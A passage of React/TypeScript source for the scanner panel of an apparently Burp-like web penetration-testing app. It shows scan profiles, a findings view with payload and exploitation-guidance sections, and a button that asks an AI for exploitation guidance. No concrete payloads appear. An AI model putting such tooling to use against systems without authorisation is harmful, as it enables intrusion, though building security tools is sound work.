  index: number
  onRemove: (id: string) => void
}) {
  const elapsed = task.endTime
    ? task.endTime - task.startTime
    : Date.now() - task.startTime

  const statusColor: Record<string, string> = {
    queued: 'text-burp-text-muted',
    running: 'text-burp-accent',
    paused: 'text-yellow-400',
    complete: 'text-green-400',
    failed: 'text-red-400',
  }

  const statusIcon: Record<string, React.ReactNode> = {
    queued: <Clock size={10} />,
    running: <Activity size={10} className="animate-pulse" />,
    paused: <Pause size={10} />,
    complete: <Check size={10} />,
    failed: <X size={10} />,
  }

  return (
    <tr className="border-b border-burp-border/30 hover:bg-burp-selected/40">
      <td className="px-3 py-1 text-burp-text-muted">{index}</td>
      <td className="px-3 py-1 text-burp-text font-mono truncate max-w-[250px]" title={task.targetUrl}>
        {task.targetUrl}
      </td>
      <td className="px-3 py-1">
        <span className="px-1.5 py-0.5 rounded bg-burp-selected text-burp-text-bright text-[10px]">
          {task.profile}
        </span>
      </td>
      <td className="px-3 py-1">
        <span className={clsx('flex items-center gap-1 capitalize', statusColor[task.status])}>
          {statusIcon[task.status]}
          {task.status}
        </span>
      </td>
      <td className="px-3 py-1">
        <div className="flex items-center gap-2">
          <div className="flex-1 h-1.5 bg-burp-bg rounded-full overflow-hidden">
            <div
              className={clsx(
                'h-full rounded-full transition-all duration-300',
                task.status === 'failed' ? 'bg-red-400' :
                task.status === 'complete' ? 'bg-green-400' : 'bg-burp-accent'
              )}
              style={{ width: `${Math.round(task.progress)}%` }}
            />
          </div>
          <span className="text-burp-text-muted w-8 text-right">{Math.round(task.progress)}%</span>
        </div>
      </td>
      <td className="px-3 py-1 text-burp-text-muted font-mono">
        {task.status === 'queued' ? '—' : formatDuration(elapsed)}
      </td>
      <td className="px-3 py-1 text-burp-text font-mono">{task.findingsCount}</td>
      <td className="px-2 py-1">
        {(task.status === 'complete' || task.status === 'failed') && (
          <button
            onClick={() => onRemove(task.id)}
            className="p-0.5 rounded hover:bg-burp-selected text-burp-text-muted hover:text-red-400 transition-colors"
            title="Remove"
          >
            <Trash2 size={10} />
          </button>
        )}
      </td>
    </tr>
  )
}

function FindingsTree({ findings, selectedFinding, onSelect }: {
  findings: scanner.Finding[]
  selectedFinding: scanner.Finding | null
  onSelect: (finding: scanner.Finding) => void
}) {
  const [expandedSeverities, setExpandedSeverities] = useState<Set<string>>(
    () => new Set(['critical', 'high', 'medium'])
  )
  const [expandedCategories, setExpandedCategories] = useState<Set<string>>(
    () => new Set<string>()
  )

  const tree = useMemo(() => buildFindingsTree(findings), [findings])

  const toggleSeverity = (sev: string) => {
    setExpandedSeverities((prev) => {
      const next = new Set(prev)
      if (next.has(sev)) next.delete(sev)
      else next.add(sev)
      return next
    })
  }

  const toggleCategory = (key: string) => {
    setExpandedCategories((prev) => {
      const next = new Set(prev)
      if (next.has(key)) next.delete(key)
      else next.add(key)
      return next
    })
  }

  if (findings.length === 0) {
    return (
      <div className="flex flex-col items-center justify-center h-full text-burp-text-muted text-xs gap-2 px-4 text-center">
        <Shield size={28} className="opacity-30" />
        <span>No findings yet</span>
        <span className="text-[10px]">Enable passive scan or run an active scan on a target URL</span>
      </div>
    )
  }

  return (
    <div className="h-full overflow-y-auto text-xs select-none">
      {tree.map((node) => {
        const sevExpanded = expandedSeverities.has(node.severity)
        return (
          <div key={node.severity}>
            <button
              onClick={() => toggleSeverity(node.severity)}
              className={clsx(
                'w-full flex items-center gap-1.5 px-2 py-1.5 font-semibold hover:bg-burp-selected/60 transition-colors border-b border-burp-border/30',
                SEVERITY_COLORS[node.severity]
              )}
            >
              {sevExpanded ? <ChevronDown size={12} /> : <ChevronRight size={12} />}
              <span className="capitalize">{node.severity}</span>
              <span className="text-burp-text-muted font-normal">({node.total})</span>
            </button>

            {sevExpanded && node.categories.map((cat) => {
              const catKey = `${node.severity}:${cat.name}`
              const catExpanded = expandedCategories.has(catKey)
              return (
                <div key={catKey} className="pl-3">
                  <button
                    onClick={() => toggleCategory(catKey)}
                    className="w-full flex items-center gap-1.5 px-2 py-1 text-burp-text-bright hover:bg-burp-selected/40 transition-colors"
                  >
                    {catExpanded ? <ChevronDown size={10} /> : <ChevronRight size={10} />}
                    <span>{cat.displayName}</span>
                    <span className="text-burp-text-muted font-normal">({cat.findings.length})</span>
                  </button>

                  {catExpanded && cat.findings.map((finding, fi) => {
                    const isSelected = selectedFinding === finding
                    return (
                      <button
                        key={fi}
                        onClick={() => onSelect(finding)}
                        className={clsx(
                          'w-full flex items-center gap-1.5 pl-8 pr-2 py-1 text-left truncate transition-colors',
                          isSelected
                            ? 'bg-burp-selected border-l-2 border-l-burp-accent text-burp-text-bright'
                            : 'text-burp-text hover:bg-burp-selected/30'
                        )}
                        title={`${finding.check_name}: ${finding.url}`}
                      >
                        <span className="text-burp-text-muted font-mono shrink-0">└</span>
                        <span className="truncate">
                          <span className="text-burp-text-muted">{finding.check_name}:</span>{' '}
                          <span className="font-mono text-[10px]">{getHostname(finding.url)}</span>
                        </span>
                      </button>
                    )
                  })}
                </div>
              )
            })}
          </div>
        )
      })}
    </div>
  )
}

function FindingDetail({ finding, onDismiss, onDismissType, onEditorContextMenu }: { finding: scanner.Finding; onDismiss?: (f: scanner.Finding) => void; onDismissType?: (checkName: string) => void; onEditorContextMenu?: (e: React.MouseEvent) => void }) {
  const [activeReqTab, setActiveReqTab] = useState<'pretty' | 'raw' | 'headers' | 'hex' | 'inspector'>('raw')
  const [activeRespTab, setActiveRespTab] = useState<'pretty' | 'raw' | 'headers' | 'hex' | 'render' | 'inspector'>('raw')
  const [showNonprint, setShowNonprint] = useState(false)
  const [wordWrap, setWordWrap] = useState(true)

  const toast = useToastStore.getState().addToast
  const highlight = useNavigationStore.getState().highlightTool

  const cweInfo = getCweInfo(finding.check_name)
  const confidence = getConfidence(finding.check_name)
  const description = getDescription(finding)
  const exploitation = getExploitGuide(finding.check_name)
  const remediation = getRemediation(finding.check_name)
  const rawRequest = buildRawRequest(finding)

  const handleSendToRepeater = () => {
    useRepeaterStore.getState().addTab({ rawRequest, url: finding.url, method: 'GET' })
    highlight('repeater')
    toast('Sent to Repeater', 'success')
  }

  const handleSendToIntruder = () => {
    useIntruderStore.getState().setTemplate(rawRequest)
    highlight('intruder')
    toast('Sent to Intruder', 'success')
  }

  const handleSendToAi = () => {
    useAiStore.getState().sendWithContext(
      `Analyze this vulnerability and provide exploitation guidance:\n\nCheck: ${finding.check_name}\nSeverity: ${finding.severity}\nURL: ${finding.url}\nParameter: ${finding.parameter || 'N/A'}\nPayload: ${finding.payload || 'N/A'}`,
      JSON.stringify(finding, null, 2)
    )
    highlight('ai')
    toast('Sent to AI for analysis', 'success')
  }

  const handleInvestigate = () => {
    const { selectedProvider, selectedModel } = useAiStore.getState()
    useInvestigationStore.getState().startInvestigation(
      JSON.stringify(finding, null, 2),
      selectedProvider,
      selectedModel
    )
    highlight('ai')
    toast('AI Investigation started', 'success')
  }

  const handleAddToTracker = async () => {
    const trackerStore = useTrackerStore.getState()
    if (!trackerStore.dbOpen) {
      toast('Open a tracker database first in the Issue Tracker tab', 'warn')
      return
    }
    try {
      await trackerStore.addIssue(finding)
      highlight('tracker')
      toast(`Added ${finding.check_name} to issue tracker`, 'success')
    } catch (e) {
      toast(`Failed to add to tracker: ${e}`, 'error')
    }
  }

  const handleCopyAsCurl = () => {
    const cmd = copyAsCurl('GET', finding.url)
    writeClipboard(cmd)
    toast('Copied as curl', 'success')
  }

  const handlePushToSysReptor = async () => {
    try {
      const goWindow = window as unknown as Record<string, unknown>
      const goMain = (goWindow.go as Record<string, unknown> | undefined)?.main as Record<string, unknown> | undefined
      const app = goMain?.App as Record<string, ((...a: unknown[]) => Promise<unknown>)> | undefined
      if (!app?.PushFindingToSysReptor) {
        toast('SysReptor backend not available', 'error')
        return
      }
      await app.PushFindingToSysReptor(JSON.stringify(finding), '')
      toast('Finding pushed to SysReptor', 'success')
    } catch (err) {
      toast(`SysReptor push failed: ${err instanceof Error ? err.message : String(err)}`, 'error')
    }
  }

  const confidenceColor: Record<string, string> = {
    Certain: 'text-green-400',
    Firm: 'text-yellow-400',
    Tentative: 'text-orange-400',
  }

  return (
    <div className="h-full overflow-y-auto p-3 space-y-3">
      {/* Header */}
      <div className={clsx('rounded-lg border p-3', SEVERITY_BG[finding.severity.toLowerCase()] || SEVERITY_BG.info)}>
        <h2 className="text-sm font-bold text-burp-text-bright mb-2">{finding.check_name}</h2>
        <div className="flex items-center gap-3 flex-wrap text-xs">
          <SeverityBadge severity={finding.severity} />
          {cweInfo && (
            <>
              <span className="px-1.5 py-0.5 rounded bg-burp-bg/50 text-burp-text font-mono">{cweInfo.cwe}</span>
              <span className="px-1.5 py-0.5 rounded bg-burp-bg/50 text-burp-text-muted">{cweInfo.owasp}</span>
              <span className="text-burp-text-muted">CVSS: <span className="text-burp-text-bright font-mono">{cweInfo.cvss}</span></span>
            </>
          )}
          <span className={clsx('font-medium', confidenceColor[confidence])}>
            {confidence}
          </span>
        </div>
        {/* Dismiss actions */}
        <div className="flex items-center gap-2 mt-2 pt-2 border-t border-white/10">
          <button
            onClick={() => onDismiss?.(finding)}
            className="px-2 py-1 text-[10px] rounded bg-burp-bg border border-burp-border text-burp-text-muted hover:text-red-400 hover:border-red-800 transition-colors"
            title="Dismiss this specific finding"
          >
            Dismiss
          </button>
          <button
            onClick={() => onDismissType?.(finding.check_name)}
            className="px-2 py-1 text-[10px] rounded bg-burp-bg border border-burp-border text-burp-text-muted hover:text-red-400 hover:border-red-800 transition-colors"
            title={`Dismiss all "${finding.check_name}" findings`}
          >
            Dismiss all {finding.check_name}
          </button>
        </div>
      </div>

      {/* Target */}
      <DetailSection title="Target">
        <div className="space-y-2">
          <div>
            <span className="text-[10px] text-burp-text-muted uppercase tracking-wider">URL</span>
            <div className="flex items-center gap-2 mt-0.5">
              <code className="text-xs font-mono text-burp-text bg-burp-bg border border-burp-border rounded px-2 py-1 break-all flex-1">
                {finding.url}
              </code>
              <button
                onClick={() => { writeClipboard(finding.url); toast('URL copied', 'success') }}
                className="burp-btn text-xs py-1 px-2 shrink-0"
                title="Copy URL"
              >
                <Copy size={12} />
              </button>
              <button
                onClick={() => window.open(finding.url, '_blank')}
                className="burp-btn text-xs py-1 px-2 shrink-0"
                title="Open in browser"
              >
                <ExternalLink size={12} />
              </button>
            </div>
          </div>
          {finding.parameter && (
            <div>
              <span className="text-[10px] text-burp-text-muted uppercase tracking-wider">Parameter</span>
              <div className="text-xs font-mono text-burp-accent mt-0.5">{finding.parameter}</div>
            </div>
          )}
          <div>
            <span className="text-[10px] text-burp-text-muted uppercase tracking-wider">Method</span>
            <div className="text-xs font-mono text-burp-text mt-0.5">{finding.check_name.includes('passive') ? 'N/A' : 'GET'}</div>
          </div>
        </div>
      </DetailSection>

      {/* Payload & Evidence */}
      {(finding.payload || finding.evidence) && (
        <DetailSection title="Payload & Evidence">
          <div className="space-y-2">
            {finding.payload && (
              <div>
                <span className="text-[10px] text-burp-text-muted uppercase tracking-wider">Payload</span>
                <pre className="text-xs font-mono text-red-400 bg-burp-bg border border-burp-border rounded p-2 mt-0.5 whitespace-pre-wrap break-all max-h-32 overflow-auto">
                  {finding.payload}
                </pre>
              </div>
            )}
            {finding.evidence && (
              <div>
                <span className="text-[10px] text-burp-text-muted uppercase tracking-wider">Evidence</span>
                <pre className="text-xs font-mono text-burp-text bg-burp-bg border border-burp-border rounded p-2 mt-0.5 whitespace-pre-wrap break-all max-h-48 overflow-auto">
                  {finding.evidence}
                </pre>
              </div>
            )}
          </div>
        </DetailSection>
      )}

      {/* Description */}
      <DetailSection title="Description">
        <p className="text-xs text-burp-text leading-relaxed">{description}</p>
      </DetailSection>

      {/* Exploitation Guidance */}
      {exploitation.length > 0 && (
        <DetailSection title="Exploitation Guidance">
          <div className="space-y-3">
            <ol className="space-y-1">
              {exploitation.map((step, i) => (
                <li key={i} className="text-xs text-burp-text leading-relaxed font-mono">
                  {step}
                </li>
              ))}
            </ol>
            <div className="border-t border-burp-border pt-2 mt-2">
              <span className="text-[10px] text-burp-text-muted uppercase tracking-wider">pry Tools</span>
              <div className="flex flex-col gap-1 mt-1">
                <button onClick={handleSendToRepeater} className="flex items-center gap-2 text-xs text-burp-accent hover:text-burp-text-bright transition-colors text-left">
                  <Send size={10} /> Send to Repeater for manual testing
                </button>
                <button onClick={handleSendToIntruder} className="flex items-center gap-2 text-xs text-burp-accent hover:text-burp-text-bright transition-colors text-left">
                  <Terminal size={10} /> Send to Intruder for payload fuzzing
                </button>
                <button onClick={handleSendToAi} className="flex items-center gap-2 text-xs text-burp-accent hover:text-burp-text-bright transition-colors text-left">
                  <Brain size={10} /> Ask AI for exploitation guidance
                </button>
                <button onClick={handleInvestigate} className="flex items-center gap-2 text-xs text-burp-accent hover:text-burp-text-bright transition-colors text-left">
                  <ScanSearch size={10} /> Launch autonomous investigation
                </button>
              </div>
            </div>
          </div>
        </DetailSection>
      )}

      {/* Remediation */}
      {remediation.length > 0 && (
        <DetailSection title="Remediation" defaultOpen={false}>
          <ul className="space-y-1">
            {remediation.map((item, i) => (
              <li key={i} className="text-xs text-burp-text leading-relaxed flex items-start gap-2">
                <Shield size={10} className="text-green-400 shrink-0 mt-0.5" />
                {item}
              </li>
            ))}
          </ul>
        </DetailSection>
      )}

      {/* Action Buttons */}
      <div className="flex flex-wrap gap-1.5 py-1">
        <button onClick={handleSendToRepeater} className="burp-btn text-[10px] py-1 px-2 flex items-center gap-1">
          <Send size={10} /> Repeater
        </button>
        <button onClick={handleSendToIntruder} className="burp-btn text-[10px] py-1 px-2 flex items-center gap-1">
          <Terminal size={10} /> Intruder
        </button>
        <button onClick={handleSendToAi} className="burp-btn text-[10px] py-1 px-2 flex items-center gap-1">
          <Brain size={10} /> AI
        </button>
        <button onClick={handleInvestigate} className="burp-btn text-[10px] py-1 px-2 flex items-center gap-1 border-burp-accent/40 text-burp-accent">
          <ScanSearch size={10} /> Investigate
        </button>
        <button onClick={handleAddToTracker} className="burp-btn text-[10px] py-1 px-2 flex items-center gap-1">
          <AlertTriangle size={10} /> Tracker
        </button>
        <button onClick={handleCopyAsCurl} className="burp-btn text-[10px] py-1 px-2 flex items-center gap-1">
          <Copy size={10} /> curl
        </button>
        <button onClick={handlePushToSysReptor} className="burp-btn text-[10px] py-1 px-2 flex items-center gap-1 border-green-600/40 text-green-400">
          <Upload size={10} /> SysReptor
        </button>
      </div>

      {/* Request / Response — full content with evidence highlighting */}
      <div className="h-[600px] flex flex-col border border-burp-border rounded overflow-hidden">
        <div className="px-3 py-1.5 bg-burp-sidebar text-xs font-semibold text-burp-text-bright border-b border-burp-border flex items-center justify-between">
          <span>Request / Response</span>
          <button
            onClick={() => setShowNonprint(!showNonprint)}
            className={clsx('text-[10px] px-1.5 py-0.5 rounded transition-colors', showNonprint ? 'text-burp-accent bg-burp-accent/10' : 'text-burp-text-muted')}
          >
            \n
          </button>
        </div>
        <div className="h-[calc(100%-32px)]">
          <SplitPane vertical defaultSizes={[50, 50]}>
            <div className="flex-1 flex flex-col border-b border-burp-border overflow-hidden">
              <div className="flex border-b border-burp-border bg-burp-panel shrink-0 overflow-x-auto">
                {(['pretty', 'raw', 'headers', 'hex', 'inspector'] as const).map((tab) => (
                  <button
                    key={tab}
                    onClick={() => setActiveReqTab(tab)}
                    className={clsx(
                      'px-3 py-1 text-[10px] capitalize transition-colors border-b-2',
                      activeReqTab === tab
                        ? 'text-burp-accent border-burp-accent'
                        : 'text-burp-text-muted border-transparent hover:text-burp-text'
                    )}
                  >
                    {tab}
                  </button>
                ))}
                <div className="flex-1" />
                <button
                  onClick={() => setWordWrap(!wordWrap)}
                  className={`px-2 py-1 text-[10px] transition-colors ${wordWrap ? 'text-burp-accent' : 'text-burp-text-muted'}`}
                  title="Toggle Word Wrap"
                >
                  Wrap
                </button>
                <div className="px-2 py-1 text-[10px] text-burp-text-muted uppercase font-semibold">Request</div>
              </div>
              <div className="flex-1 min-h-0 relative" onContextMenu={onEditorContextMenu}>
                {activeReqTab === 'raw' && (
                  <MonacoEditor
                    value={finding.raw_request || buildRawRequest(finding)}
                    language={detectRawRequestLanguage(finding.raw_request || buildRawRequest(finding))}
                    readOnly
                    height="100%"
                    wordWrap={wordWrap}
                  />
                )}
                {activeReqTab === 'headers' && (() => {
                  const req = finding.raw_request || buildRawRequest(finding);
                  const parsed = parseRawRequest(req, finding.url);
                  return (
                    <MonacoEditor
                      value={Object.entries(parsed.headers || {}).flatMap(([k, vs]) => (vs || []).map(v => `${k}: ${v}`)).join('\n')}
                      language="http"
                      readOnly
                      height="100%"
                      wordWrap={wordWrap}
                    />
                  );
                })()}
                {activeReqTab === 'pretty' && (
                  <MonacoEditor
                    value={prettifyHttpMessage(finding.raw_request || buildRawRequest(finding), { showNonPrintable: showNonprint }).value}
                    language="http"
                    readOnly
                    height="100%"
                    wordWrap={wordWrap}
                  />
                )}
                {activeReqTab === 'hex' && (
                  <MonacoEditor
                    value={toHex(finding.raw_request || buildRawRequest(finding))}
                    language="text"
                    readOnly
                    height="100%"
                    wordWrap={false}
                  />
                )}
                {activeReqTab === 'inspector' && (
                  <div className="h-full overflow-auto bg-burp-panel">
                    <InspectorView
                      method="GET"
                      url={finding.url}
                      protocol="HTTP/1.1"
                      headers={{}}
                      body={decodeBody(finding.payload)}
                    />
                  </div>
                )}
              </div>
            </div>

            <div className="flex-1 flex flex-col overflow-hidden">
              <div className="flex border-b border-burp-border bg-burp-panel shrink-0 overflow-x-auto">
                {(['pretty', 'raw', 'headers', 'hex', 'render', 'inspector'] as const).map((tab) => (
                  <button
                    key={tab}
                    onClick={() => setActiveRespTab(tab)}
                    className={clsx(
                      'px-3 py-1 text-[10px] capitalize transition-colors border-b-2',
                      activeRespTab === tab
                        ? 'text-burp-accent border-burp-accent'
                        : 'text-burp-text-muted border-transparent hover:text-burp-text'
                    )}
                  >
                    {tab}
                  </button>
                ))}
                <div className="flex-1" />
                <button
                  onClick={() => setWordWrap(!wordWrap)}
                  className={`px-2 py-1 text-[10px] transition-colors ${wordWrap ? 'text-burp-accent' : 'text-burp-text-muted'}`}
                  title="Toggle Word Wrap"
                >
                  Wrap
                </button>
                <div className="px-2 py-1 text-[10px] text-burp-text-muted uppercase font-semibold">Response</div>
              </div>
              {finding.evidence && (
                <div className="flex items-center justify-between px-2 py-1 bg-burp-bg border-b border-burp-border shrink-0">
                  <span className="text-[10px] font-semibold text-burp-text-muted uppercase tracking-wider">
                    Response — evidence: "{finding.evidence.slice(0, 60)}{finding.evidence.length > 60 ? '...' : ''}"
                  </span>
                  <span className="text-[9px] px-1.5 py-0.5 rounded bg-yellow-900/30 text-yellow-400 border border-yellow-800/40">
                    Use Ctrl+F to find evidence in response
                  </span>
                </div>
              )}
              <div className="flex-1 min-h-0 relative" onContextMenu={onEditorContextMenu}>
                {activeRespTab === 'raw' && (
                  <MonacoEditor
                    value={finding.raw_response || finding.evidence || ''}
                    language={detectRawResponseLanguage(finding.raw_response || finding.evidence || '')}
                    readOnly
                    height="100%"
                    wordWrap={wordWrap}
                  />
                )}
                {activeRespTab === 'headers' && (
                  !looksLikeHttpResponse(finding.raw_response) ? <RespNonHttp evidence={finding.evidence} /> : (() => {
                  const parsed = parseRawResponse(finding.raw_response || "");
                  return (
                    <MonacoEditor
                      value={Object.entries(parsed.headers || {}).flatMap(([k, vs]) => (vs || []).map(v => `${k}: ${v}`)).join('\n')}
                      language="http"
                      readOnly
                      height="100%"
                      wordWrap={wordWrap}
                    />
                  );
                })())}
                {activeRespTab === 'render' && (
                  !looksLikeHttpResponse(finding.raw_response) ? <RespNonHttp evidence={finding.evidence} /> : (() => {
                  const res = finding.raw_response || '';
                  const parsed = parseRawResponse(res);
                  const body = decodeBody(parsed.body, { sanitize: false });
                  const ct = getHeaderValue(parsed.headers as Record<string, string[]> | undefined, 'content-type');
                  if (isHtmlResponse(body, ct)) {
                    return (
                      <div className="h-full overflow-auto bg-white">
                        <iframe srcDoc={body} sandbox="allow-same-origin" className="w-full h-full border-0" title="Response render" />
                      </div>
                    );
                  }
                  return (
                    <div className="flex items-center justify-center h-full text-burp-text-muted text-sm">
                      Response is not HTML — render not available.
                    </div>
                  );
                })())}
                {activeRespTab === 'pretty' && (
                  !looksLikeHttpResponse(finding.raw_response) ? <RespNonHttp evidence={finding.evidence} /> : (
                  <MonacoEditor
                    value={prettifyHttpMessage(finding.raw_response || "", { showNonPrintable: showNonprint }).value}
                    language="http"
                    readOnly
                    height="100%"
                    wordWrap={wordWrap}
                  />
                ))}
                {activeRespTab === 'hex' && (
                  <MonacoEditor
                    value={toHex(finding.raw_response || finding.evidence || '')}
                    language="text"
                    readOnly
                    height="100%"
                    wordWrap={false}
                  />
                )}
                {activeRespTab === 'inspector' && (
                  !looksLikeHttpResponse(finding.raw_response) ? <RespNonHttp evidence={finding.evidence} /> : (
                  <div className="h-full overflow-auto bg-burp-panel">
                    {(() => {
                      const res = parseRawResponse(finding.raw_response || '')
                      return (
                        <InspectorView
                          method=""
                          url=""
                          protocol={res.statusLine || "HTTP/1.1 200 OK"}
                          headers={res.headers}
                          body={res.body}
                          isResponse
                        />
                      )
                    })()}
                  </div>
                ))}
              </div>
            </div>
          </SplitPane>
        </div>
      </div>
    </div>
  )
}

// ---------------------------------------------------------------------------
// Main component
// ---------------------------------------------------------------------------

// Descriptions for built-in scan profiles
const PROFILE_DESCRIPTIONS: Record<string, { summary: string; checks: string; speed: string; use: string }> = {
  quick: {
    summary: 'Fast surface scan — 8 checks',
    checks: 'XSS reflected, SQLi error, SSRF, open redirect, security headers, CORS, CSRF, info disclosure',
    speed: '~30s per target • 10 concurrent • 5s timeout per check',
    use: 'CI/CD pipelines, quick triage, high-traffic sites where speed matters',
  },
  normal: {
    summary: 'Balanced scan — 19 checks',
    checks: 'All quick checks + SQLi boolean/time/union, command injection, path traversal, XXE, SSTI, JWT, IDOR, HTTP smuggling',
    speed: '~3–5 min per target • 5 concurrent • 10s timeout per check',
    use: 'Standard web app assessments — good coverage without excessive noise',
  },
  deep: {
    summary: 'Comprehensive scan — all 60+ checks',
    checks: 'Full check suite including GraphQL, cache poisoning, shellshock, Log4Shell, deserialization, DNS rebinding, HTML5 audit, rate limiting, WebSocket injection, and all injection variants',
    speed: '~15–30 min per target • 3 concurrent • 15s timeout per check',
    use: 'Full penetration tests, thorough assessments, pre-production security reviews',
  },
  api: {
    summary: 'API-focused scan — REST & GraphQL',
    checks: 'GraphQL introspection, batch attacks, mass assignment, JWT weakness, CORS, IDOR, injection in JSON/XML bodies, auth bypass, rate limiting',
    speed: '~5 min per target • 5 concurrent • 12s timeout per check',
    use: 'REST APIs, GraphQL endpoints, microservices, mobile backend testing',
  },
  passive: {
    summary: 'Passive only — no active requests sent',
    checks: 'Response analysis only: security headers, sensitive data in responses, CORS headers, cookie flags, CSP policy, SRI, information disclosure',
    speed: 'Instant — analyses responses already captured by proxy',
    use: 'Low-impact audit, compliance review, monitoring in-scope traffic without extra requests',
  },
}

const DEFAULT_PROFILE_DESC = {
  summary: 'Default — all enabled checks',
  checks: 'Uses the current scanner configuration with all loaded checks',
  speed: 'Variable based on check count',
  use: 'Custom check selection via the scanner configuration',
}

export function ScannerTool() {
  const {
    findings,
    passiveScanEnabled,
    togglePassiveScan,
    selectedFinding,
    setSelectedFinding,
    severityFilter,
    setSeverityFilter,
    scanning,
    dismissedIds,
    dismissedCheckTypes,
    dismissFinding,
    dismissCheckType,
    restoreDismissed,
    profiles,
    selectedProfile,
    setSelectedProfile,
    fetchProfiles,
    scanQueue,
    removeScanTask,
    queueScan,
    clearFindings,
    discoveryResults,
    discoveryRunning,
    startDiscovery,
    clearDiscovery,
    subscribe,
  } = useScannerStore()

  const [activeTab, setActiveTab] = useState<'findings' | 'discovery'>('findings')
  const [discoveryInput, setDiscoveryInput] = useState('')
  const [scanUrlInput, setScanUrlInput] = useState('')
  const [showScanModal, setShowScanModal] = useState(false)
  const [scanConcurrency, setScanConcurrency] = useState(4)
  const [scanTimeout, setScanTimeout] = useState(10)
  const [scanFollowRedirect, setScanFollowRedirect] = useState(true)
  const [scanMaxRedirects, setScanMaxRedirects] = useState(5)
  const [scanUserAgent, setScanUserAgent] = useState('pry/1.0 Security Scanner')
  const [scanRateLimit, setScanRateLimit] = useState(0)
  const [scanVerifyTLS, setScanVerifyTLS] = useState(false)
  const [scanCustomHeaders, setScanCustomHeaders] = useState('')
  const [showAdvanced, setShowAdvanced] = useState(false)
  const [exportFormat, setExportFormat] = useState<'html' | 'json' | 'csv'>('html')
  const [enabledCategories, setEnabledCategories] = useState<string[]>([...allCategories])
  const [extensionsEnabled, setExtensionsEnabled] = useState(true)
  const [contextMenu, setContextMenu] = useState<{ x: number; y: number; finding: scanner.Finding } | null>(null)
  const [, setTick] = useState(0)
  const [respView, setRespView] = useState<'raw' | 'pretty'>('raw')

  const getFindingContextItems = useCallback((finding: scanner.Finding): ContextMenuItem[] => {
    const rawReq = buildRawRequest(finding)
    return [
      ...clipboardSection(),
      sep(),
      copyAsSubmenu('GET', finding.url),
      sep(),
      ...sendToSection(rawReq, finding.url, 'GET'),
      sep(),
      extensionsSubmenu(finding.url, rawReq),
      openInBrowserItem(finding.url),
      openInDomEditorItem(finding.url),
    ]
  }, [])

  const handleEditorContextMenu = useCallback((e: React.MouseEvent) => {
    if (!selectedFinding) return
    e.preventDefault()
    setContextMenu({ x: e.clientX, y: e.clientY, finding: selectedFinding })
  }, [selectedFinding])

  useEffect(() => { fetchProfiles() }, [fetchProfiles])

  // Subscribe to real-time scanner events (findings, progress, completion)
  useEffect(() => { return subscribe() }, [subscribe])

  useEffect(() => {
    const hasRunning = scanQueue.some((t) => t.status === 'running')
    if (!hasRunning) return
    const timer = setInterval(() => setTick((t) => t + 1), 1000)
    return () => clearInterval(timer)
  }, [scanQueue])

  const filteredFindings = useMemo(() => {
    return findings.filter((f) => {
      // Severity filter
      if (severityFilter !== 'all' && f.severity.toLowerCase() !== severityFilter) return false
      // Dismissed individual findings
      const id = `${f.check_name}:${f.url}:${f.parameter || ''}:${f.payload || ''}`
      if (dismissedIds.has(id)) return false
      // Dismissed check types
      if (dismissedCheckTypes.has(f.check_name)) return false
      return true
    })
  }, [findings, severityFilter, dismissedIds, dismissedCheckTypes])

  const countBySeverity = useCallback(
    (sev: string) => findings.filter((f) => f.severity.toLowerCase() === sev).length,
    [findings]
  )

  const activeScanCount = scanQueue.filter((t) => t.status === 'running').length

  const handleScan = async () => {
    if (!scanUrlInput.trim()) return
    const customHeaders: Record<string, string> = {}
    for (const line of scanCustomHeaders.split('\n')) {
      const colon = line.indexOf(':')
      if (colon > 0) {
        customHeaders[line.slice(0, colon).trim()] = line.slice(colon + 1).trim()
      }
    }
    const extraConfig: ScanExtraConfig = {
      userAgent: scanUserAgent || undefined,
      customHeaders: Object.keys(customHeaders).length > 0 ? customHeaders : undefined,
      rateLimit: scanRateLimit > 0 ? scanRateLimit : undefined,
      verifyTls: scanVerifyTLS || undefined,
    }
    const hasExtra = extraConfig.userAgent || extraConfig.customHeaders || extraConfig.rateLimit || extraConfig.verifyTls
    await queueScan(scanUrlInput.trim(), selectedProfile || undefined, hasExtra ? extraConfig : undefined)
    setShowScanModal(false)
  }

  const handleExport = async () => {
    try {
      const w = window as unknown as { go: { main: { App: { ExportReport: (fmt: string) => Promise<string> } } } }
      const path = await w.go.main.App.ExportReport(exportFormat)
      if (path) {
        useToastStore.getState().addToast(`Report exported to ${path}`, 'success')
      }
    } catch (e) {
      useToastStore.getState().addToast(`Export failed: ${e}`, 'error')
    }
  }

  return (
    <div className="flex flex-col h-full">
      {/* ─── Scanner Toolbar ─── */}
      <div className="flex items-center gap-2 px-3 py-1.5 bg-burp-panel border-b border-burp-border shrink-0 flex-wrap">
        <button
          onClick={() => setShowScanModal(true)}
          className="burp-btn-accent flex items-center gap-1.5 text-xs py-1"
        >
          <Play size={12} />
          New Scan
        </button>

        <button
          disabled={activeScanCount === 0}
          className="burp-btn flex items-center gap-1 text-xs py-1 disabled:opacity-40"
          title="Pause / Resume scan"
          onClick={async () => {
            try {
              const { PauseScan, ResumeScan } = await import('../../../wailsjs/go/main/App')
              const hasPaused = scanQueue.some((t: ScanTask) => t.status === 'paused')
              if (hasPaused) {
                await ResumeScan()
              } else {
                await PauseScan()
              }
            } catch (e) {
              console.error('Pause/Resume failed:', e)
            }
          }}
        >
          <Pause size={12} />
        </button>

        <button
          disabled={activeScanCount === 0}
          className="burp-btn flex items-center gap-1 text-xs py-1 disabled:opacity-40"
          title="Stop scan"
          onClick={async () => {
            try {
              const { StopScan } = await import('../../../wailsjs/go/main/App')
              await StopScan()
            } catch (e) {
              console.error('Stop scan failed:', e)
            }
          }}
        >
          <Square size={12} />
        </button>

        <div className="w-px h-5 bg-burp-border" />

        <div className="flex items-center gap-1.5">
          <select value={exportFormat} onChange={(e) => setExportFormat(e.target.value as 'html' | 'json' | 'csv')} className="burp-input text-xs py-1">
            <option value="html">HTML</option>
            <option value="json">JSON</option>
            <option value="csv">CSV</option>
          </select>
          <button
            onClick={() => void handleExport()}
            disabled={findings.length === 0}
            className="burp-btn flex items-center gap-1 text-xs py-1"
          >
            <Download size={12} />
            Export
          </button>
        </div>

        <div className="w-px h-5 bg-burp-border" />

        {profiles.length > 0 && (
          <div className="flex items-center gap-1.5">
            <span className="text-[10px] text-burp-text-muted">Profile:</span>
            <div className="relative group">
              <select
                value={selectedProfile ?? ''}
                onChange={(e) => setSelectedProfile(e.target.value || null)}
                className="burp-input text-xs py-1 pr-6"
              >
                <option value="">Normal (default)</option>
                {profiles.map((p) => {
                  const desc = PROFILE_DESCRIPTIONS[p.Name.toLowerCase()]
                  return (
